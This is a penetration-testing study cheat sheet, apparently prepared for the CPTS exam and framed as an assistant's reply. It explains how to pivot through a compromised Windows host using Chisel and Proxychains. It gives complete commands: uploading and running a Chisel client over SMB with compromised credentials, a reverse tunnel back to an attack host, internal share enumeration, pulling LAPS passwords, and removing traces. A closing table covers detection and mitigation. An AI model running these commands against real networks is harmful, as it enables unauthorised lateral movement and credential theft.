

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "Pivoting"
  - "Tunneling"
date: "2026-09-04"
status: complete
difficulty: intermediate
---

# Pivoting & Tunneling with Chisel and Proxychains

> **🎯 Objective:** Establish a SOCKS5 proxy tunnel through a compromised host to route CrackMapExec traffic into isolated internal networks.

---

## 📋 Overview

When direct network access to a target (like an internal Domain Controller) is blocked, attackers use pivoting. **Chisel** is a fast TCP/UDP tunneling tool that operates over HTTP. Combined with **Proxychains**, it allows any Linux tool to route its traffic through a compromised Windows host, effectively bypassing network segmentation and firewalls.

**Key Concepts:**
- Reverse vs. Forward Tunneling
- SOCKS5 Proxy Routing
- Proxychains Configuration
- CME Command Execution (`-x` for CMD, `-X` for PowerShell)

---

## 🔍 Phase 1: Tunnel Setup

### Method 1: Reverse Tunnel (Recommended 🏆)
*Best for bypassing inbound firewall rules on the target network.*

**Step 1: Start Chisel Server on Attack Host (Linux)**
```bash
# Download, extract, and make executable
wget https://github.com/jpillora/chisel/releases/download/v1.7.7/chisel_1.7.7_linux_amd64.gz -O chisel.gz -q
gunzip -d chisel.gz && chmod +x chisel

# Start reverse server (listens on port 8080 by default)
./chisel server --reverse
```

**Step 2: Upload Chisel to Target (Windows)**
```bash
# Download Windows binary and upload via CME
wget https://github.com/jpillora/chisel/releases/download/v1.7.7/chisel_1.7.7_windows_amd64.gz -O chisel.exe.gz -q
gunzip -d chisel.exe.gz
crackmapexec smb <COMPROMISED_IP> -u <user> -p '<pass>' --put-file ./chisel.exe C:\\Windows\\Temp\\chisel.exe
```

**Step 3: Execute Chisel Client on Target**
```bash
# Use -x (cmd.exe) to connect back to the attack host's port 8080
crackmapexec smb <COMPROMISED_IP> -u <user> -p '<pass>' -x "C:\Windows\Temp\chisel.exe client <ATTACK_IP>:8080 R:socks"
```
*Note: `R:socks` tells the Chisel server to open a SOCKS proxy on port 1080.*

---

### Method 2: Forward Tunnel (Alternative)
*Requires the target to allow inbound connections on port 8080.*

**Step 1: Start Chisel Server on Target (Windows)**
```bash
crackmapexec smb <COMPROMISED_IP> -u <user> -p '<pass>' -x "C:\Windows\Temp\chisel.exe server --socks5"
```

**Step 2: Connect Chisel Client from Attack Host (Linux)**
```bash
sudo chisel client <COMPROMISED_IP>:8080 socks
```

---

## 💥 Phase 2: Proxychains Configuration

Before routing traffic, ensure Proxychains is configured to use the Chisel SOCKS5 proxy (default port 1080).

```bash
# Edit the configuration file
sudo nano /etc/proxychains.conf

# Ensure the [ProxyList] section at the bottom contains ONLY this:
[ProxyList]
socks5  127.0.0.1 1080
```
> [!TIP] Verify the Tunnel
> Run `netstat -lnpt | grep 1080` on your attack host. You should see `chisel` listening on `127.0.0.1:1080`.

---

## ⚔️ Phase 3: Execution & Cleanup

### Execute CME Through the Tunnel
Prefix your CME command with `proxychains4 -q`. The `-q` (quiet) flag suppresses noisy `[proxychains]` routing logs.

```bash
# Example: Enumerate shares on an internal DC (172.16.1.10)
sudo proxychains4 -q crackmapexec smb 172.16.1.10 -u <user> -p '<pass>' --shares

# Example: Run a module on the internal network
sudo proxychains4 -q crackmapexec ldap 172.16.1.10 -u <user> -p '<pass>' -M laps
```

### Cleanup: Kill the Chisel Process
Always clean up your tracks. Use `-X` to execute PowerShell and forcefully stop the Chisel process on the target.

```bash
crackmapexec smb <COMPROMISED_IP> -u <user> -p '<pass>' -X "Stop-Process -Name chisel -Force"
```
*After running this, the initial CME command that started Chisel will terminate, and you can `CTRL+C` the Chisel server on your attack host.*

---

## 🗺️ Exam Mental Model

```text
Identify Internal Network -> Upload Chisel to Pivot Host -> Start Reverse Tunnel (Linux Server, Windows Client) -> Verify Port 1080 -> Configure proxychains.conf -> Execute CME with `proxychains4 -q` -> Cleanup with `-X Stop-Process`.
```

> [!SUCCESS] Pivoting Rule of Thumb
> Always default to a **Reverse Tunnel**. Inbound firewall rules on corporate networks are strict, but outbound HTTP/HTTPS traffic (like port 8080 or 443) is almost always allowed, making reverse connections highly reliable.

---

## 🛡️ Defensive Perspective

| Attack / Misconfiguration | Detection | Mitigation |
|---|---|---|
| Chisel Execution | EDR alerts on `chisel.exe` spawning from `cmd.exe` or `powershell.exe` in `C:\Windows\Temp`. | Restrict execution of unsigned binaries in temp directories. Monitor for anomalous process trees. |
| Reverse Tunnel Traffic | Network IDS/IPS detecting long-lived, high-volume HTTP connections to external, non-business IP addresses. | Implement strict egress filtering. Block outbound connections to unknown IPs on non-standard ports (like 8080). |
| Proxychains Scanning | SIEM alerts on a single internal host suddenly scanning or authenticating to multiple internal assets. | Implement network micro-segmentation and Zero Trust architecture to limit lateral movement. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **Reverse tunnels** are preferred because they bypass inbound firewall restrictions on the target network.
> 2. In CME, **`-x`** executes via `cmd.exe`, while **`-X`** executes via `PowerShell.exe`.
> 3. Always use **`proxychains4 -q`** to suppress verbose routing logs and keep output clean.
> 4. The Chisel reverse client command `R:socks` automatically binds the proxy to port `1080` on the attack host.
> 5. Always clean up by killing the chisel process (`Stop-Process -Name chisel -Force`) to avoid leaving noisy artifacts.

---

## 🔗 Related Topics

- [[Pivoting: Chisel & SSH Dynamic Port Forwarding]]
- [[Network Scanning through Proxychains]]
- [[Active Directory: Lateral Movement Techniques]]
- [[Evasion: Living off the Land Binaries (LOLBins)]]

---

## 🧪 Practice

- [ ] Download both Linux and Windows Chisel binaries and make them executable.
- [ ] Set up a reverse tunnel from a compromised Windows machine to your Linux attack host.
- [ ] Configure `/etc/proxychains.conf` and verify port 1080 is listening.
- [ ] Successfully run a CME `--shares` or `-M laps` command against an internal IP using `proxychains4 -q`.
- [ ] Cleanly terminate the tunnel using the `-X` PowerShell execution flag.
```

Let me know if you have any questions about how Chisel's `R:socks` routing works under the hood, or if you are ready to wrap up this module!